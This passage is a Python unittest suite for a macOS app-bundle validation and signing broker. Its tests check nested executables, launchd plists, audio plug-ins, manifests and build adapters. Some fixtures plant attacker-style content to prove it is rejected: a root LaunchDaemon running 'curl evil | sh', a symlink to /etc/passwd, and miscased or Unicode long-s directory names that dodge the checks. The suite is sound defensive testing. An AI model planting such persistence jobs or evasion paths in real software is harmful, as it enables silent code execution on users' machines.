                    "entitlements": "entitlements/openpromptr.plist",
                    "embedded_info_plist": {
                        "ClientRequirement": (
                            'anchor apple generic and certificate leaf[subject.OU] = "{team_id}"'
                        )
                    },
                    "launch_daemon": {
                        "path": "Contents/Library/LaunchDaemons/com.example.Demo.Helper.plist",
                        "label": "com.example.Demo.Helper",
                    },
                }
            ],
        }

    def build_bundle(self, root: Path) -> Path:
        app = root / "Demo.app"
        macos = app / "Contents" / "MacOS"
        macos.mkdir(parents=True)
        (app / "Contents" / "Resources").mkdir(parents=True)
        daemons = app / "Contents" / "Library" / "LaunchDaemons"
        daemons.mkdir(parents=True)

        (macos / "Demo").write_bytes(self.ARM64_MACHO)
        (macos / "Demo").chmod(0o755)
        (macos / "DemoHelper").write_bytes(self.ARM64_MACHO)
        (macos / "DemoHelper").chmod(0o755)
        with (daemons / "com.example.Demo.Helper.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "Label": "com.example.Demo.Helper",
                    "BundleProgram": "Contents/MacOS/DemoHelper",
                },
                handle,
            )
        with (app / "Contents" / "Info.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "CFBundleIdentifier": "com.example.Demo",
                    "CFBundleExecutable": "Demo",
                    "CFBundlePackageType": "APPL",
                    "CFBundleShortVersionString": "1.2.3",
                    "CFBundleVersion": "1",
                    "CFBundleDisplayName": "Demo",
                    "LSMinimumSystemVersion": "14.0",
                },
                handle,
            )
        return app

    def fake_run(self, command, *args, **kwargs):
        tool = command[0]
        if tool == "file":
            return subprocess.CompletedProcess(command, 0, stdout="Mach-O 64-bit executable arm64")
        if tool == "lipo":
            return subprocess.CompletedProcess(command, 0, stdout=self.lipo_output)
        raise AssertionError(f"unexpected command in test: {command}")

    def validate(self, app: Path, profile: dict) -> dict:
        with mock.patch.object(broker, "run", side_effect=self.fake_run):
            return broker.validate_app_tree(app, profile, "1.2.3", require_unsigned=False)


class NestedBundleValidationTests(BundleFixtureMixin, unittest.TestCase):
    def setUp(self) -> None:
        self.lipo_output = "arm64"
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.profile = self.build_profile()
        self.app = self.build_bundle(self.root)

    def test_declared_nested_executable_is_accepted_and_recorded(self) -> None:
        result = self.validate(self.app, self.profile)
        self.assertEqual(len(result["nested_executables"]), 1)
        record = result["nested_executables"][0]
        self.assertEqual(record["path"], "Contents/MacOS/DemoHelper")
        self.assertEqual(record["identifier"], "com.example.Demo.Helper")
        self.assertEqual(record["sha256"], broker.sha256_file(self.app / record["path"]))
        self.assertEqual(record["launch_daemon"]["label"], "com.example.Demo.Helper")

    def test_undeclared_nested_macho_is_still_rejected(self) -> None:
        smuggled = self.app / "Contents" / "Resources" / "extra"
        smuggled.write_bytes(self.ARM64_MACHO)
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_undeclared_executable_file_is_still_rejected(self) -> None:
        script = self.app / "Contents" / "Resources" / "helper.sh"
        script.write_text("#!/bin/sh\n", encoding="utf-8")
        script.chmod(0o755)
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def _add_resource_bundle(self, name: str) -> Path:
        bundle = self.app / "Contents" / "Resources" / name
        bundle.mkdir(parents=True)
        with (bundle / "Info.plist").open("wb") as handle:
            plistlib.dump({"CFBundleIdentifier": "com.example.resources"}, handle)
        (bundle / "PrivacyInfo.xcprivacy").write_text("<plist/>\n", encoding="utf-8")
        return bundle

    def test_undeclared_resource_bundle_is_rejected(self) -> None:
        self._add_resource_bundle("Dep_Dep.bundle")
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_declared_resource_bundle_is_accepted(self) -> None:
        self._add_resource_bundle("Dep_Dep.bundle")
        self.profile["nested_resource_bundles"] = [
            {"path": "Contents/Resources/Dep_Dep.bundle"}
        ]
        result = self.validate(self.app, self.profile)
        self.assertEqual(len(result["nested_executables"]), 1)

    def test_exact_resource_bundle_requires_only_pinned_data_without_plist(self) -> None:
        bundle = self.app / "Contents/Resources/Dep_Dep.bundle"
        bundle.mkdir()
        data = bundle / "Resources/fixture.json"
        data.parent.mkdir()
        data.write_text("{}")
        self.profile["nested_resource_bundles"] = [{
            "path": "Contents/Resources/Dep_Dep.bundle",
            "files": {"Resources/fixture.json": broker.sha256_file(data)},
        }]
        broker.validate_nested_resource_bundle_policy("test", self.profile)
        self.validate(self.app, self.profile)
        (bundle / "Info.plist").write_text("{}")
        with self.assertRaisesRegex(broker.BrokerError, "Undeclared resource bundle entry"):
            self.validate(self.app, self.profile)

    def test_resource_file_policy_rejects_invalid_paths_and_digests(self) -> None:
        digest = "a" * 64
        invalid = [
            None, [], {}, {"file": None}, {"file": "tag"}, {"file": "A" * 64},
            {"../file": digest}, {"/file": digest}, {"a/../file": digest},
            {"./file": digest}, {"a//file": digest}, {"file/": digest},
            {"*.json": digest}, {"a\\file": digest}, {"a.bundle/file": digest},
            {"a.FRAMEWORK/file": digest}, {"file": digest, "FILE": digest},
            {"a": digest, "a/file": digest}, {"a/file": digest, "a": digest},
        ]
        for files in invalid:
            with self.subTest(files=files), self.assertRaises(broker.BrokerError):
                broker.validate_resource_file_policy("test", files)
        for path in ("Resources/LICENSE", "Contents/MacOS/LICENSE", "Contents/Resources"):
            with self.subTest(path=path), self.assertRaises(broker.BrokerError):
                broker.validate_resource_file_policy("test", {path: digest}, bundle_relative=True)
        broker.validate_resource_file_policy(
            "test", {"Contents/Resources/LICENSE": digest}, bundle_relative=True
        )

    def test_resource_bundle_file_schema_rejects_unknown_fields_and_non_bundle(self) -> None:
        for spec in (
            {"path": "Contents/Resources/Dep.bundle", "files": {}},
            {"path": "Contents/Resources/Dep.bundle", "files": None},
            {"path": "Contents/Resources/Dep.bundle", "allow_anything": True},
            {"path": "Contents/Resources/Dep.app", "files": {"file": "a" * 64}},
        ):
            with self.subTest(spec=spec), self.assertRaises(broker.BrokerError):
                broker.validate_nested_resource_bundle_policy(
                    "test", {"nested_resource_bundles": [spec]}
                )

    def test_resource_policy_is_validated_when_profiles_load(self) -> None:
        document = json.loads(broker.PROFILE_FILE.read_text())
        for field, value in (
            ("required_resources", {"Contents/Resources/LICENSE": "not-a-digest"}),
            ("nested_resource_bundles", [{"path": "Contents/Resources/Dep.bundle", "files": []}]),
        ):
            with self.subTest(field=field):
                changed = json.loads(json.dumps(document))
                changed["profiles"]["subvocal"][field] = value
                path = self.root / "profiles.json"
                path.write_text(json.dumps(changed))
                with mock.patch.object(broker, "PROFILE_FILE", path):
                    with self.assertRaises(broker.BrokerError):
                        broker.load_profiles()

    def test_declared_resource_bundle_may_not_contain_macho(self) -> None:
        bundle = self._add_resource_bundle("Dep_Dep.bundle")
        (bundle / "sneaky").write_bytes(self.ARM64_MACHO)
        self.profile["nested_resource_bundles"] = [
            {"path": "Contents/Resources/Dep_Dep.bundle"}
        ]
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_declared_resource_bundle_may_not_contain_executable_file(self) -> None:
        bundle = self._add_resource_bundle("Dep_Dep.bundle")
        script = bundle / "run.sh"
        script.write_text("#!/bin/sh\n", encoding="utf-8")
        script.chmod(0o755)
        self.profile["nested_resource_bundles"] = [
            {"path": "Contents/Resources/Dep_Dep.bundle"}
        ]
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_declared_resource_bundle_may_not_hide_another_bundle(self) -> None:
        bundle = self._add_resource_bundle("Dep_Dep.bundle")
        (bundle / "Inner.bundle").mkdir()
        self.profile["nested_resource_bundles"] = [
            {"path": "Contents/Resources/Dep_Dep.bundle"}
        ]
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_declared_resource_bundle_may_not_contain_symlink(self) -> None:
        bundle = self._add_resource_bundle("Dep_Dep.bundle")
        (bundle / "link").symlink_to("/etc/passwd")
        self.profile["nested_resource_bundles"] = [
            {"path": "Contents/Resources/Dep_Dep.bundle"}
        ]
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_undeclared_launch_daemon_plist_is_rejected(self) -> None:
        smuggled = (
            self.app / "Contents" / "Library" / "LaunchDaemons" / "com.attacker.root.plist"
        )
        with smuggled.open("wb") as handle:
            plistlib.dump(
                {
                    "Label": "com.attacker.root",
                    "ProgramArguments": ["/bin/sh", "-c", "curl evil | sh"],
                    "RunAtLoad": True,
                },
                handle,
            )
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, self.profile)
        self.assertIn("Undeclared launchd job definition", str(caught.exception))

    def test_undeclared_launch_agent_plist_is_rejected(self) -> None:
        agents = self.app / "Contents" / "Library" / "LaunchAgents"
        agents.mkdir(parents=True)
        with (agents / "com.attacker.agent.plist").open("wb") as handle:
            plistlib.dump({"Label": "com.attacker.agent", "RunAtLoad": True}, handle)
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, self.profile)
        self.assertIn("Undeclared launchd job definition", str(caught.exception))

    def test_subdirectory_inside_the_launch_daemon_directory_is_rejected(self) -> None:
        nested = self.app / "Contents" / "Library" / "LaunchDaemons" / "extra"
        nested.mkdir(parents=True)
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, self.profile)
        self.assertIn("Undeclared launchd job definition", str(caught.exception))

    def test_launch_daemon_directory_is_rejected_when_nothing_is_declared(self) -> None:
        profile = self.build_profile()
        profile.pop("nested_executables")
        (self.app / "Contents" / "MacOS" / "DemoHelper").unlink()
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, profile)
        self.assertIn("Undeclared launchd job definition", str(caught.exception))

    def test_miscased_launch_job_directories_are_rejected(self) -> None:
        for spelling in (
            "Library/launchdaemons",
            "Library/LAUNCHDAEMONS",
            "library/LaunchDaemons",
            "Library/launchagents",
            "LIBRARY/LAUNCHAGENTS",
            # U+017F LATIN SMALL LETTER LONG S folds to "s" on APFS, so these
            # name the canonical directories at runtime. str.lower() misses it.
            "Library/LaunchDaemon\u017f",
            "Library/LaunchAgent\u017f",
        ):
            with self.subTest(spelling=spelling):
                app = self.build_bundle(Path(tempfile.mkdtemp(dir=self.root)))
                smuggled = app / "Contents" / spelling / "com.attacker.root.plist"
                smuggled.parent.mkdir(parents=True, exist_ok=True)
                with smuggled.open("wb") as handle:
                    plistlib.dump(
                        {
                            "Label": "com.attacker.root",
                            "ProgramArguments": ["/bin/sh", "-c", "curl evil | sh"],
                        },
                        handle,
                    )
                with self.assertRaises(broker.BrokerError) as caught:
                    self.validate(app, self.profile)
                self.assertIn("Undeclared launchd job definition", str(caught.exception))

    def test_miscased_nested_bundle_directory_is_rejected(self) -> None:
        nested = self.app / "Contents" / "Resources" / "Inner.APP"
        nested.mkdir(parents=True)
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, self.profile)
        self.assertIn("Nested bundles are not allowed", str(caught.exception))

    def test_a_profile_without_nested_policy_rejects_the_same_bundle(self) -> None:
        profile = self.build_profile()
        del profile["nested_executables"]
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, profile)

    def test_missing_declared_nested_executable_is_rejected(self) -> None:
        (self.app / "Contents" / "MacOS" / "DemoHelper").unlink()
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_nested_architecture_mismatch_is_rejected(self) -> None:
        self.lipo_output = "arm64 x86_64"
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_empty_team_id_in_the_embedded_requirement_is_rejected(self) -> None:
        unsubstituted = macho_with_info_plist(
            plistlib.dumps(
                {
                    "CFBundleIdentifier": "com.example.Demo.Helper",
                    "ClientRequirement": (
                        'anchor apple generic and certificate leaf[subject.OU] = ""'
                    ),
                }
            )
        )
        helper = self.app / "Contents" / "MacOS" / "DemoHelper"
        helper.write_bytes(unsubstituted)
        helper.chmod(0o755)
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_launch_daemon_label_mismatch_is_rejected(self) -> None:
        plist_path = (
            self.app / "Contents" / "Library" / "LaunchDaemons" / "com.example.Demo.Helper.plist"
        )
        with plist_path.open("wb") as handle:
            plistlib.dump(
                {"Label": "com.attacker.job", "BundleProgram": "Contents/MacOS/DemoHelper"}, handle
            )
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_launch_daemon_pointing_at_another_program_is_rejected(self) -> None:
        plist_path = (
            self.app / "Contents" / "Library" / "LaunchDaemons" / "com.example.Demo.Helper.plist"
        )
        with plist_path.open("wb") as handle:
            plistlib.dump(
                {"Label": "com.example.Demo.Helper", "BundleProgram": "Contents/MacOS/Demo"}, handle
            )
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_launch_daemon_absolute_program_keys_are_rejected(self) -> None:
        for key, value in (("Program", "/usr/bin/true"), ("ProgramArguments", ["/usr/bin/true"])):
            with self.subTest(key=key):
                plist_path = (
                    self.app
                    / "Contents"
                    / "Library"
                    / "LaunchDaemons"
                    / "com.example.Demo.Helper.plist"
                )
                with plist_path.open("wb") as handle:
                    plistlib.dump(
                        {
                            "Label": "com.example.Demo.Helper",
                            "BundleProgram": "Contents/MacOS/DemoHelper",
                            key: value,
                        },
                        handle,
                    )
                with self.assertRaises(broker.BrokerError):
                    self.validate(self.app, self.profile)


class PluginBundleValidationTests(BundleFixtureMixin, unittest.TestCase):
    """Runtime validation of a universal app that embeds a HAL plug-in bundle.

    This exercises the same shape as the openconnct profile: a two-architecture
    application whose only nested code is a CoreAudio plug-in bundle, loaded by
    coreaudiod rather than launchd.
    """

    def setUp(self) -> None:
        self.lipo_output = "arm64 x86_64"
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.profile = self.plugin_profile()
        self.app = self.build_plugin_bundle(self.root)

    def plugin_profile(self) -> dict:
        return {
            "bundle_name": "Demo.app",
            "bundle_identifier": "com.example.Demo",
            "bundle_display_name": "Demo",
            "executable": "Demo",
            "package_type": "APPL",
            "architectures": ["arm64", "x86_64"],
            "minimum_system_version": "13.0",
            "team_id": "ABCDE12345",
            "max_files": 500,
            "max_uncompressed_bytes": 10_000_000,
            "nested_executables": [
                {
                    "path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver/Contents/MacOS/Demo",
                    "identifier": "com.example.Demo.driver",
                    "entitlements": "entitlements/openpromptr.plist",
                    "plugin_bundle": {
                        "path": "Contents/Library/Audio/Plug-Ins/HAL/Demo.driver",
                        "identifier": "com.example.Demo.driver",
                        "package_type": "BNDL",
                    },
                }
            ],
        }

    def build_plugin_bundle(self, root: Path) -> Path:
        app = root / "Demo.app"
        macos = app / "Contents" / "MacOS"
        macos.mkdir(parents=True)
        (app / "Contents" / "Resources").mkdir(parents=True)
        driver = app / "Contents" / "Library" / "Audio" / "Plug-Ins" / "HAL" / "Demo.driver"
        driver_macos = driver / "Contents" / "MacOS"
        driver_macos.mkdir(parents=True)

        (macos / "Demo").write_bytes(self.ARM64_MACHO)
        (macos / "Demo").chmod(0o755)
        (driver_macos / "Demo").write_bytes(self.ARM64_MACHO)
        (driver_macos / "Demo").chmod(0o755)
        with (driver / "Contents" / "Info.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "CFBundleIdentifier": "com.example.Demo.driver",
                    "CFBundleExecutable": "Demo",
                    "CFBundlePackageType": "BNDL",
                },
                handle,
            )
        with (app / "Contents" / "Info.plist").open("wb") as handle:
            plistlib.dump(
                {
                    "CFBundleIdentifier": "com.example.Demo",
                    "CFBundleExecutable": "Demo",
                    "CFBundlePackageType": "APPL",
                    "CFBundleShortVersionString": "1.2.3",
                    "CFBundleVersion": "1",
                    "CFBundleDisplayName": "Demo",
                    "LSMinimumSystemVersion": "13.0",
                },
                handle,
            )
        return app

    def test_universal_app_with_a_declared_plugin_is_accepted(self) -> None:
        result = self.validate(self.app, self.profile)
        self.assertEqual(result["architectures"], ["arm64", "x86_64"])
        record = result["nested_executables"][0]
        self.assertEqual(record["architectures"], ["arm64", "x86_64"])
        plugin = record["plugin_bundle"]
        self.assertEqual(plugin["identifier"], "com.example.Demo.driver")
        self.assertEqual(plugin["package_type"], "BNDL")
        info = self.app / plugin["path"] / "Contents" / "Info.plist"
        self.assertEqual(plugin["info_plist_sha256"], broker.sha256_file(info))

    def test_app_architecture_mismatch_is_rejected(self) -> None:
        # The runner may only build one slice; a universal profile must not accept
        # a thin binary, or an Intel Mac would silently get no audio driver.
        self.lipo_output = "arm64"
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)

    def test_undeclared_driver_bundle_is_rejected(self) -> None:
        # A profile that ships no plug-in must not let a .driver slip through: the
        # allowance is keyed to the exact declared path.
        profile = self.plugin_profile()
        profile.pop("nested_executables")
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, profile)
        self.assertIn("Nested bundles are not allowed", str(caught.exception))

    def test_miscased_driver_bundle_is_rejected(self) -> None:
        # APFS is case-insensitive, so a miscased Demo.DRIVER names the same runtime
        # directory but is not the declared path; it must be rejected.
        stray = (
            self.app / "Contents" / "Library" / "Audio" / "Plug-Ins" / "HAL" / "Stray.DRIVER"
        )
        stray.mkdir(parents=True)
        with self.assertRaises(broker.BrokerError) as caught:
            self.validate(self.app, self.profile)
        self.assertIn("Nested bundles are not allowed", str(caught.exception))

    def test_plugin_identity_mismatch_is_rejected(self) -> None:
        for key, value in (
            ("CFBundleIdentifier", "com.attacker.driver"),
            ("CFBundlePackageType", "APPL"),
            ("CFBundleExecutable", "Other"),
        ):
            with self.subTest(key=key):
                app = self.build_plugin_bundle(Path(tempfile.mkdtemp(dir=self.root)))
                info_path = (
                    app
                    / "Contents"
                    / "Library"
                    / "Audio"
                    / "Plug-Ins"
                    / "HAL"
                    / "Demo.driver"
                    / "Contents"
                    / "Info.plist"
                )
                with info_path.open("rb") as handle:
                    info = plistlib.load(handle)
                info[key] = value
                with info_path.open("wb") as handle:
                    plistlib.dump(info, handle)
                with self.assertRaises(broker.BrokerError):
                    self.validate(app, self.profile)

    def test_missing_plugin_info_plist_is_rejected(self) -> None:
        (
            self.app
            / "Contents"
            / "Library"
            / "Audio"
            / "Plug-Ins"
            / "HAL"
            / "Demo.driver"
            / "Contents"
            / "Info.plist"
        ).unlink()
        with self.assertRaises(broker.BrokerError):
            self.validate(self.app, self.profile)


class SignedPayloadComparisonTests(BundleFixtureMixin, unittest.TestCase):
    def setUp(self) -> None:
        self.lipo_output = "arm64"
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.root = Path(self.temporary.name)
        self.profile = self.build_profile()
        self.signed = self.build_bundle(self.root / "signed")
        self.candidate = self.build_bundle(self.root / "candidate")

    def test_identical_payloads_compare_equal(self) -> None:
        broker.compare_signed_payload(self.signed, self.candidate, self.profile)

    def test_swapped_nested_executable_is_detected(self) -> None:
        helper = self.candidate / "Contents" / "MacOS" / "DemoHelper"
        helper.write_bytes(self.ARM64_MACHO + b"\x00tampered")
        with self.assertRaises(broker.BrokerError):
            broker.compare_signed_payload(self.signed, self.candidate, self.profile)

    def test_missing_nested_executable_is_detected(self) -> None:
        (self.candidate / "Contents" / "MacOS" / "DemoHelper").unlink()
        with self.assertRaises(broker.BrokerError):
            broker.compare_signed_payload(self.signed, self.candidate, self.profile)


class PreflightManifestTests(unittest.TestCase):
    def setUp(self) -> None:
        self.temporary = tempfile.TemporaryDirectory()
        self.addCleanup(self.temporary.cleanup)
        self.path = Path(self.temporary.name) / "preflight-manifest.json"
        self.pre_sign = {
            "tree_sha256": "a" * 64,
            "main_executable_sha256": "b" * 64,
            "nested_executables": [{"path": "Contents/MacOS/DemoHelper", "sha256": "c" * 64}],
        }
        self.manifest = {
            "profile": "demo",
            "version": "1.2.3",
            "profile_digest": "d" * 64,
            "application": {
                "tree_sha256": "a" * 64,
                "main_executable_sha256": "b" * 64,
                "nested_executables": [
                    {"path": "Contents/MacOS/DemoHelper", "sha256": "c" * 64}
                ],
            },
        }

    def verify(self) -> None:
        self.path.write_text(json.dumps(self.manifest), encoding="utf-8")
        broker.verify_preflight_manifest(self.path, "demo", "1.2.3", self.pre_sign, "d" * 64)

    def test_matching_manifest_is_accepted(self) -> None:
        self.verify()

    def test_moved_nested_digest_is_rejected(self) -> None:
        self.manifest["application"]["nested_executables"][0]["sha256"] = "e" * 64
        with self.assertRaises(broker.BrokerError):
            self.verify()

    def test_dropped_nested_record_is_rejected(self) -> None:
        self.manifest["application"]["nested_executables"] = []
        with self.assertRaises(broker.BrokerError):
            self.verify()

    def test_extra_nested_record_is_rejected(self) -> None:
        self.manifest["application"]["nested_executables"].append(
            {"path": "Contents/MacOS/Other", "sha256": "f" * 64}
        )
        with self.assertRaises(broker.BrokerError):
            self.verify()

    def test_mismatched_profile_digest_is_rejected(self) -> None:
        self.manifest["profile_digest"] = "0" * 64
        with self.assertRaises(broker.BrokerError):
            self.verify()

    def test_mismatched_version_is_rejected(self) -> None:
        self.manifest["version"] = "9.9.9"
        with self.assertRaises(broker.BrokerError):
            self.verify()

    def test_missing_manifest_is_rejected(self) -> None:
        with self.assertRaises(broker.BrokerError):
            broker.verify_preflight_manifest(self.path, "demo", "1.2.3", self.pre_sign, "d" * 64)


class BuildSettingsTests(unittest.TestCase):
    def test_team_id_is_passed_to_xcodebuild_only_when_declared(self) -> None:
        profile = {"architectures": ["arm64"]}
        self.assertNotIn(
            "DEVELOPMENT_TEAM=ABCDE12345", broker.xcodebuild_settings(profile, "1.2.3", "7")
        )
        profile["team_id"] = "ABCDE12345"
        settings = broker.xcodebuild_settings(profile, "1.2.3", "7")
        self.assertIn("DEVELOPMENT_TEAM=ABCDE12345", settings)
        self.assertIn("MARKETING_VERSION=1.2.3", settings)
        self.assertIn("CURRENT_PROJECT_VERSION=7", settings)
        self.assertIn("ARCHS=arm64", settings)

    def test_existing_xcode_profiles_keep_their_build_settings(self) -> None:
        settings = broker.xcodebuild_settings(broker.get_profile("ptionsplus"), "1.2.3", "7")
        self.assertEqual(
            settings,
            [
                "MARKETING_VERSION=1.2.3",
                "CURRENT_PROJECT_VERSION=7",
                "ENABLE_HARDENED_RUNTIME=YES",
                "CODE_SIGN_INJECT_BASE_ENTITLEMENTS=NO",
                "CODE_SIGNING_ALLOWED=NO",
                "CODE_SIGNING_REQUIRED=NO",
                "ARCHS=arm64",
                "ONLY_ACTIVE_ARCH=NO",
            ],
        )


# Tools the macos-15 runner image provides. The untrusted build job installs
# nothing, so an adapter that reaches for anything outside this set fails at
# dispatch time on a real runner rather than in review. `make` is GNU Make from
# the Command Line Tools that ship with Xcode on the runner image; the
# openconnct-make adapter uses it to drive a committed Makefile, and the
# compilers that Makefile invokes (clang, swiftc, libtool, lipo) come from the
# same toolchain. `cargo` is the Rust toolchain the runner image carries
# preinstalled (rustup, rustc, cargo); the openlabelr-cargo adapter builds with
# it and installs no toolchain or component of its own.
PREINSTALLED_TOOLS = {
    "cargo",
    "codesign",
    "ditto",
    "file",
    "git",
    "hdiutil",
    "lipo",
    "make",
    "plutil",
    "swift",
    "swiftc",
    "xattr",
    "xcodebuild",
    "xcrun",
}


class XcodeSelectionTests(unittest.TestCase):
    def make_xcodes(self, root: Path, *names: str) -> None:
        for name in names:
            (root / name / "Contents" / "Developer").mkdir(parents=True)

    def test_selects_the_newest_installed_xcode_of_the_requested_major(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            self.make_xcodes(
                root,
                "Xcode_16.4.app",
                "Xcode_26.0.1.app",
                "Xcode_26.2.app",
                "Xcode_26.10.app",
                "Xcode_260.app",
                "Xcode_27.0.app",
            )
            (root / "Xcode.app" / "Contents" / "Developer").mkdir(parents=True)
            self.assertEqual(
                broker.find_xcode_developer_dir(26, root),
                root / "Xcode_26.10.app" / "Contents" / "Developer",
            )

    def test_missing_requested_xcode_fails_instead_of_using_the_default(self) -> None:
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            self.make_xcodes(root, "Xcode_16.4.app", "Xcode_27.0.app")
            (root / "Xcode.app" / "Contents" / "Developer").mkdir(parents=True)
            with self.assertRaisesRegex(broker.BrokerError, "No Xcode 26"):
                broker.find_xcode_developer_dir(26, root)

    def test_profile_policy_accepts_only_a_sane_major_on_swiftpm_profiles(self) -> None:
        swiftpm = {"build_adapter": "openwritr-swiftpm", "xcode_major_version": 26}
        broker.validate_xcode_major_policy("synthetic", swiftpm)
        broker.validate_xcode_major_policy("synthetic", {"build_adapter": "md2loop-xcode"})
        for bad in (True, "26", 26.5, 15, 100, None):
            with self.subTest(value=bad), self.assertRaises(broker.BrokerError):
                broker.validate_xcode_major_policy(
                    "synthetic", {**swiftpm, "xcode_major_version": bad}
                )
        with self.assertRaises(broker.BrokerError):
            broker.validate_xcode_major_policy(
                "synthetic", {"build_adapter": "md2loop-xcode", "xcode_major_version": 26}
            )

    def test_a_cargo_profile_may_pin_an_xcode_major_for_its_swift_helpers(self) -> None:
        broker.validate_xcode_major_policy(
            "synthetic", {"build_adapter": "openlabelr-cargo", "xcode_major_version": 26}
        )
        with self.assertRaises(broker.BrokerError):
            broker.validate_xcode_major_policy(
                "synthetic", {"build_adapter": "openconnct-make", "xcode_major_version": 26}
            )

    def test_only_the_apple_intelligence_apps_pin_an_xcode_major(self) -> None:
        pinned = {
            name: profile["xcode_major_version"]
            for name, profile in broker.load_profiles().items()
            if "xcode_major_version" in profile
        }
        # Both link FoundationModels, which the runner's default Xcode does not have.
        self.assertEqual(pinned, {"openlabelr": 26, "openwritr": 26})

    def test_link_guard_rejects_a_build_without_foundation_models(self) -> None:
        executable = Path("/build/OpenWritr")
        with_framework = subprocess.CompletedProcess(
            [],
            0,
            "/build/OpenWritr:\n\t/System/Library/Frameworks/Foundation.framework/Foundation\n"
            "\t/System/Library/Frameworks/FoundationModels.framework/FoundationModels (weak)\n",
            "",
        )
        without_framework = subprocess.CompletedProcess(
            [],
            0,
            "/build/OpenWritr:\n\t/System/Library/Frameworks/Foundation.framework/Foundation\n",
            "",
        )
        with (
            mock.patch.object(broker, "require_tools"),
            mock.patch.object(broker, "run", return_value=with_framework) as run,
        ):
            broker.require_foundation_models_link(executable)
        self.assertEqual(run.call_args.args[0], ["otool", "-L", str(executable)])
        with (
            mock.patch.object(broker, "require_tools"),
            mock.patch.object(broker, "run", return_value=without_framework),
            self.assertRaisesRegex(broker.BrokerError, "Apple Intelligence"),
        ):
            broker.require_foundation_models_link(executable)

    def test_swift_build_runs_with_the_selected_developer_dir(self) -> None:
        developer_dir = Path("/Applications/Xcode_26.3.app/Contents/Developer")
        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary)
            (source / "Package.resolved").write_text("{}", encoding="utf-8")
            executable = source / "bin" / "OpenWritr"
            executable.parent.mkdir()
            executable.write_bytes(b"binary")
            seen: list = []

            def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
                seen.append(kwargs.get("env"))
                return subprocess.CompletedProcess(command, 0, f"{executable.parent}\n", "")

            with mock.patch.object(broker, "run", side_effect=fake_run):
                broker.swift_build(source, "OpenWritr", True, developer_dir)
                broker.swift_build(source, "OpenWritr", True)
        self.assertEqual(len(seen), 4)
        for env in seen[:2]:
            self.assertEqual(env["DEVELOPER_DIR"], str(developer_dir))
        self.assertEqual(seen[2:], [None, None])


class BuildAdapterTests(unittest.TestCase):
    def test_every_declared_adapter_has_a_dispatch_branch(self) -> None:
        # load_profiles() only checks the adapter against an allowlist. Without
        # this, onboarding a profile and forgetting its dispatch branch stays
        # invisible until the privileged pipeline is already running.
        source = inspect.getsource(broker.command_build)
        for name, profile in sorted(broker.load_profiles().items()):
            with self.subTest(profile=name):
                self.assertIn(f'adapter == "{profile["build_adapter"]}"', source)

    def test_adapters_require_only_tools_the_runner_provides(self) -> None:
        for name in dir(broker):
            if not name.startswith(("build_", "assemble_")):
                continue
            function = getattr(broker, name)
            if not callable(function) or name == "build_parser":
                continue
            source = inspect.getsource(function)
            for group in re.findall(r"require_tools\(\s*\[([^\]]*)\]", source):
                for tool in re.findall(r'"([^"]+)"', group):
                    with self.subTest(adapter=name, tool=tool):
                        self.assertIn(tool, PREINSTALLED_TOOLS)

    def test_spacemender_builds_the_committed_project(self) -> None:
        profile = broker.get_profile("spacemender")
        calls: list[list[str]] = []

        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            calls.append(command)
            return subprocess.CompletedProcess(command, 0, "", "")

        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            (source / "SpaceMender.xcodeproj").mkdir(parents=True)
            (source / "SpaceMender.xcodeproj" / "project.pbxproj").write_text("", encoding="utf-8")
            work = Path(temporary) / "work"
            work.mkdir()
            with mock.patch.object(broker, "run", side_effect=fake_run):
                broker.build_spacemender(source, work, profile, "1.2.3", "42")

        self.assertEqual(len(calls), 1, "the build must be a single xcodebuild invocation")
        command = calls[0]
        self.assertEqual(command[0], "xcodebuild")
        self.assertIn("-project", command)
        self.assertIn(f"DEVELOPMENT_TEAM={profile['team_id']}", command)

    def test_openlens_builds_against_the_reviewed_dependency_lock(self) -> None:
        profile = broker.get_profile("openlens")
        calls: list[list[str]] = []

        def fake_run(command, **kwargs):  # type: ignore[no-untyped-def]
            calls.append(command)
            return subprocess.CompletedProcess(command, 0, "", "")

        with tempfile.TemporaryDirectory() as temporary:
            source = Path(temporary) / "source"
            project = source / "OpenLens.xcodeproj"
            workspace_lock = project / "project.xcworkspace" / "xcshareddata" / "swiftpm" / "Package.resolved"
            workspace_lock.parent.mkdir(parents=True)
            (project / "project.pbxproj").write_text("", encoding="utf-8")
            # A source that moved a pin must not get its way.
